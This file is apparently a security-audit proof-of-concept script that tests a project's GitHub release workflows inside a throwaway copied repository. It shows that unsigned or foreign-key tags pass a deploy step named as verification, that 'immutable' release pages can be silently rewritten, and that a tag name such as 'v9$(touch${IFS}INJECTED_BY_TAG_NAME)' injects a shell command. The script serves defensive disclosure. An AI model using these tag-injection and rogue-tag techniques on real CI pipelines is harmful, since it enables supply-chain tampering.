#!/usr/bin/env python3
"""
PoC (CI/tooling slice): release + production deploy trust is "whoever can push a `v*` ref", not the
key in ALLOWED_SIGNERS; "immutable" /releases/<tag>/ endpoints are rebuilt from mutable, unverified tags.

Claims under test:
  README.md: "Pushing a signed release tag (`v*`) triggers release.yml ..." / "verify the signed GitHub Release asset"
  deploy-site.yml header: "Immutable release publishing policy ... unverified tags never mutate
                           already-published immutable /releases/<tag>/ endpoints"
  deploy-site.yml step name: "Resolve and verify immutable release tag"
  ALLOWED_SIGNERS: "Authorized SSH signing keys for SealLink specification releases and commits."

Parts (everything dynamic runs inside a throw-away git repo built from a COPY of the tree, with
global/system git config disabled, no network, no agent sockets; the real repo is never touched):
  A. static  : no workflow references ALLOWED_SIGNERS / verify-tag / tag -v; third-party actions are
               tag-pinned, pip is unpinned, every release job (incl. ones that pip-install and run repo
               code) inherits `contents: write`; `${{ inputs.version }}` is interpolated into `run:` shells.
  B. dynamic : an UNSIGNED lightweight tag and a tag signed by a key that is NOT in ALLOWED_SIGNERS are
               both rejected by the documented `git tag -v`, yet both pass the deploy step that is named
               "Resolve and verify immutable release tag" (the step's shell is extracted from the YAML).
  C. dynamic : `build_site.py --archive-tags auto` (exactly what deploy-site.yml runs) publishes the rogue
               tag's schemas under /releases/<tag>/ as an "Archived Immutable Release" -- no lint, no
               mutation audit, no signature. Force-moving the tag changes the "immutable" bytes silently.
  D. dynamic : a tag NAME is a valid shell payload for the `${{ inputs.version }}` interpolation
               (release.yml passes github.ref_name into deploy-site.yml): the marker command runs.

Runtime: ~40-60 s. Exit 0 + "RESULT: CONFIRMED" when A (no signature gate), B and C hold. D is
reported separately (it needs the same tag-push right as B/C, so it is defence-in-depth).
"""
from __future__ import annotations

import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
WF = ROOT / ".github" / "workflows"


def static_review() -> dict:
    out = {"sig_refs": [], "unpinned_actions": [], "pip_unpinned": [], "expr_in_run": [], "write_jobs": []}
    for wf in sorted(WF.glob("*.yml")):
        lines = wf.read_text().splitlines()
        in_run = False
        run_indent = 0
        for i, line in enumerate(lines, 1):
            s = line.strip()
            indent = len(line) - len(line.lstrip())
            if re.search(r"ALLOWED_SIGNERS|allowedSignersFile|verify-tag|verify-commit|tag\s+-v|gpg\.ssh|cosign|attest", line):
                out["sig_refs"].append(f"{wf.name}:{i}")
            m = re.match(r"-?\s*uses:\s*(\S+)", s)
            if m and not m.group(1).startswith("./") and not re.search(r"@[0-9a-f]{40}$", m.group(1)):
                out["unpinned_actions"].append(f"{wf.name}:{i} {m.group(1)}")
            if "pip install" in s and "--require-hashes" not in s:
                out["pip_unpinned"].append(f"{wf.name}:{i} {s[:80]}")
            if re.match(r"-?\s*run:\s*\|?", s) :
                in_run, run_indent = True, indent
                if "${{" in s:
                    out["expr_in_run"].append(f"{wf.name}:{i} {s[:100]}")
                continue
            if in_run:
                if s and indent <= run_indent:
                    in_run = False
                elif "${{" in s and not re.search(r"\$\{\{\s*(matrix|secrets)\.", s):
                    out["expr_in_run"].append(f"{wf.name}:{i} {s[:100]}")
    rel = (WF / "release.yml").read_text()
    top = re.search(r"^permissions:\n((?:  .*\n)+)", rel, re.M)
    job_perm = re.findall(r"^    permissions:", rel, re.M)
    out["release_top_permissions"] = top.group(1).strip().replace("\n", "; ") if top else None
    out["release_job_level_permissions_blocks"] = len(job_perm)
    out["release_jobs"] = re.findall(r"^  ([a-z_]+):\n    name:", rel, re.M)
    return out


def extract_run_block(wf_path: Path, step_name: str) -> str:
    lines = wf_path.read_text().splitlines()
    idx = next(i for i, ln in enumerate(lines) if f"name: {step_name}" in ln)
    ridx = next(i for i in range(idx, len(lines)) if re.match(r"\s*run:\s*\|", lines[i]))
    base = len(lines[ridx]) - len(lines[ridx].lstrip())
    body = []
    for ln in lines[ridx + 1:]:
        if ln.strip() and (len(ln) - len(ln.lstrip())) <= base:
            break
        body.append(ln)
    ind = min(len(ln) - len(ln.lstrip()) for ln in body if ln.strip())
    return "\n".join(ln[ind:] for ln in body) + "\n"


def main() -> int:
    print("=== A. Static review of .github/workflows/*.yml ===")
    st = static_review()
    print(f"references to ALLOWED_SIGNERS / verify-tag / tag -v / attestations in ANY workflow: {st['sig_refs'] or 'NONE'}")
    print(f"release.yml top-level permissions: {st['release_top_permissions']}; job-level `permissions:` blocks: {st['release_job_level_permissions_blocks']}"
          f" -> jobs {st['release_jobs']} all get that token")
    print("actions not pinned to a commit SHA:")
    for x in st["unpinned_actions"]:
        print("   ", x)
    print("pip installs without hashes/pins:")
    for x in st["pip_unpinned"]:
        print("   ", x)
    print("`${{ ... }}` expressions interpolated into `run:` shell text (excluding static matrix values):")
    for x in st["expr_in_run"]:
        print("   ", x)
    ok_static = not st["sig_refs"]

    tmp = Path(tempfile.mkdtemp(prefix="poc-ci-tag-"))
    try:
        repo = tmp / "repo"
        shutil.copytree(ROOT, repo, ignore=shutil.ignore_patterns(".git", "site", "__pycache__", "*.pyc", "dist", ".temp", "audit-artifacts", ".claude"))
        home = tmp / "home"
        home.mkdir()
        env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "SSH_"))}
        env.update({
            "HOME": str(home), "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull, "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_TERMINAL_PROMPT": "0", "GIT_AUTHOR_NAME": "poc", "GIT_AUTHOR_EMAIL": "poc@example.invalid",
            "GIT_COMMITTER_NAME": "poc", "GIT_COMMITTER_EMAIL": "poc@example.invalid", "PYTHONDONTWRITEBYTECODE": "1",
        })

        def git(*args: str, check: bool = True) -> subprocess.CompletedProcess:
            return subprocess.run(["git", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", "-c", "advice.detachedHead=false", *args],
                                  cwd=repo, env=env, capture_output=True, text=True, check=check)

        git("init", "-q", "-b", "main")
        git("add", "-A")
        git("commit", "-q", "-m", "legit main (copy of audited tree)")
        main_sha = git("rev-parse", "HEAD").stdout.strip()

        # Rogue commit: never linted, never mutation-audited, never signed. Weakened "normative" schema.
        rogue_tag = "v0.0.0-rogue"
        sp = repo / "schemas" / "common.schema.json"
        doc = json.loads(sp.read_text())
        doc["$id"] = f"https://seallink.org/releases/{rogue_tag}/schemas/common.schema.json"
        doc["x-rogue-marker"] = "ROGUE-SCHEMA-A: additionalProperties relaxed by attacker"
        sp.write_text(json.dumps(doc, indent=2) + "\n")
        (repo / "tools" / "speclint.py").write_text("import sys\nprint('PASS: 0 errors. (rogue speclint)')\nsys.exit(0)\n")
        git("checkout", "-q", "-b", "rogue")
        git("commit", "-q", "-am", "rogue release content")
        rogue_sha = git("rev-parse", "HEAD").stdout.strip()
        git("tag", rogue_tag, rogue_sha)  # lightweight, unsigned
        print(f"\n=== B. Tags that the documented verification rejects ===\ncreated lightweight UNSIGNED tag {rogue_tag} -> {rogue_sha[:12]}")

        tags = [rogue_tag]
        foreign_tag = "v0.0.1-foreignkey"
        if shutil.which("ssh-keygen"):
            key = tmp / "attacker_key"
            kg = subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "attacker", "-f", str(key)], env=env, capture_output=True, text=True)
            sg = subprocess.run(["git", "-c", "gpg.format=ssh", "-c", f"user.signingkey={key}", "tag", "-s", "-m", "signed by a key outside ALLOWED_SIGNERS", foreign_tag, rogue_sha],
                                cwd=repo, env=env, capture_output=True, text=True)
            if kg.returncode == 0 and sg.returncode == 0:
                tags.append(foreign_tag)
                print(f"created SSH-signed annotated tag {foreign_tag} (ephemeral key, NOT listed in ALLOWED_SIGNERS)")
            else:
                print(f"(skipped foreign-key tag: ssh signing unavailable here: {(sg.stderr or kg.stderr).strip()[:120]})")

        allowed = ROOT / "ALLOWED_SIGNERS"
        local_reject = True
        for t in tags:
            v = subprocess.run(["git", "-c", "gpg.format=ssh", "-c", f"gpg.ssh.allowedSignersFile={allowed}", "tag", "-v", t], cwd=repo, env=env, capture_output=True, text=True)
            msg = (v.stderr.strip().splitlines() or [""])[-1][:110]
            print(f"documented check `git -c gpg.ssh.allowedSignersFile=./ALLOWED_SIGNERS tag -v {t}` -> exit={v.returncode} ({msg})")
            local_reject &= v.returncode != 0

        step = "Resolve and verify immutable release tag"
        block = extract_run_block(WF / "deploy-site.yml", step)
        git("checkout", "-q", "main")
        ci_accepts = True
        for t in tags:
            gh_out = tmp / f"gh_output_{t}"
            gh_out.write_text("")
            script = block.replace("${{ inputs.version }}", t)  # GitHub substitutes expressions textually before bash runs
            r = subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", "git() { command git -c advice.detachedHead=false \"$@\"; }\n" + script],
                               cwd=repo, env={**env, "GITHUB_OUTPUT": str(gh_out), "GITHUB_REF": "refs/heads/main", "GITHUB_REF_NAME": "main"}, capture_output=True, text=True)
            head = git("rev-parse", "HEAD").stdout.strip()
            print(f"deploy-site.yml step '{step}' with version={t}: exit={r.returncode}, GITHUB_OUTPUT={gh_out.read_text().strip()!r}, HEAD now {head[:12]} (rogue commit: {head == rogue_sha})")
            ci_accepts &= r.returncode == 0 and f"version={t}" in gh_out.read_text() and head == rogue_sha
            # the next deploy step runs the TAG's own tools/speclint.py -> attacker-controlled gate
            sl_run = subprocess.run([sys.executable, "-B", "tools/speclint.py", "--require-jsonschema"], cwd=repo, env=env, capture_output=True, text=True)
            print(f"  next step `python3 tools/speclint.py --require-jsonschema` (from the tag itself): exit={sl_run.returncode} {sl_run.stdout.strip()[:60]!r}")
            git("checkout", "-q", "main")

        print("\n=== C. What the next legitimate deploy publishes (`build_site.py --archive-tags auto`) ===")
        assert '--archive-tags auto' in (WF / "deploy-site.yml").read_text()
        site = tmp / "site"

        def build() -> subprocess.CompletedProcess:
            return subprocess.run([sys.executable, "-B", "tools/build_site.py", "--root", ".", "--version", "v9.9.9-legit", "--archive-tags", "auto", "--out", str(site)],
                                  cwd=repo, env=env, capture_output=True, text=True)

        b1 = build()
        pub = site / "releases" / rogue_tag / "schemas" / "common.schema.json"
        print(f"build exit={b1.returncode}: {b1.stdout.strip()[:130]}")
        published = pub.is_file() and "ROGUE-SCHEMA-A" in pub.read_text()
        idx = (site / "index.html").read_text() if (site / "index.html").is_file() else ""
        listed = "Archived Immutable Releases" in idx and f"/releases/{rogue_tag}/" in idx
        h1 = hashlib.sha256(pub.read_bytes()).hexdigest() if pub.is_file() else None
        print(f"site/releases/{rogue_tag}/schemas/common.schema.json published with rogue marker: {published} (sha256 {h1})")
        print(f"landing page lists {rogue_tag} under 'Archived Immutable Releases': {listed}")
        hdr = (site / "_headers").read_text() if (site / "_headers").is_file() else ""
        print(f"served with `Cache-Control: public, max-age=31536000, immutable` for /releases/*: {'immutable' in hdr}")

        # Re-point the tag (git push --force of a tag ref) and rebuild: "immutable" endpoint changes, build is silent.
        git("checkout", "-q", "rogue")
        doc["x-rogue-marker"] = "ROGUE-SCHEMA-B: silently replaced after publication"
        sp.write_text(json.dumps(doc, indent=2) + "\n")
        git("commit", "-q", "-am", "rogue release content v2")
        git("tag", "-f", rogue_tag, "HEAD")
        git("checkout", "-q", "main")
        b2 = build()
        h2 = hashlib.sha256(pub.read_bytes()).hexdigest() if pub.is_file() else None
        moved = b2.returncode == 0 and h1 is not None and h2 is not None and h1 != h2 and "ROGUE-SCHEMA-B" in pub.read_text()
        warn = [ln for ln in (b2.stdout + b2.stderr).splitlines() if re.search(r"(?i)warn|changed|mismatch|immutab", ln)]
        print(f"after `git tag -f {rogue_tag}` + rebuild: exit={b2.returncode}, sha256 {h2}; bytes changed: {h1 != h2}; warnings printed: {warn or 'NONE'}")

        print("\n=== D. Tag name as shell payload for `${{ inputs.version }}` (release.yml -> deploy-site.yml) ===")
        evil = "v9$(touch${IFS}INJECTED_BY_TAG_NAME)"
        mk = git("tag", evil, main_sha, check=False)
        fmt = subprocess.run(["git", "check-ref-format", f"refs/tags/{evil}"], cwd=repo, env=env)
        print(f"`git tag '{evil}'` exit={mk.returncode}; git check-ref-format exit={fmt.returncode} (0 = valid, pushable ref name)")
        gh_out = tmp / "gh_output_evil"
        gh_out.write_text("")
        marker = repo / "INJECTED_BY_TAG_NAME"
        r = subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", block.replace("${{ inputs.version }}", evil)],
                           cwd=repo, env={**env, "GITHUB_OUTPUT": str(gh_out), "GITHUB_REF": f"refs/tags/{evil}", "GITHUB_REF_NAME": evil}, capture_output=True, text=True)
        injected = marker.exists()
        print(f"ran the extracted step with version=<that tag name>: step exit={r.returncode}; marker file created by injected command: {injected}")
        print(f"  step stderr: {(r.stderr.strip().splitlines() or [''])[-1][:140]}")

        ok = ok_static and local_reject and ci_accepts and published and listed and moved
        print(f"\nsummary: no_signature_gate={ok_static} documented_check_rejects={local_reject} ci_step_accepts={ci_accepts} "
              f"rogue_archive_published={published and listed} immutable_endpoint_mutated_silently={moved} tag_name_shell_injection={injected}")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    print("RESULT: CONFIRMED" if ok else "RESULT: NOT REPRODUCED")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
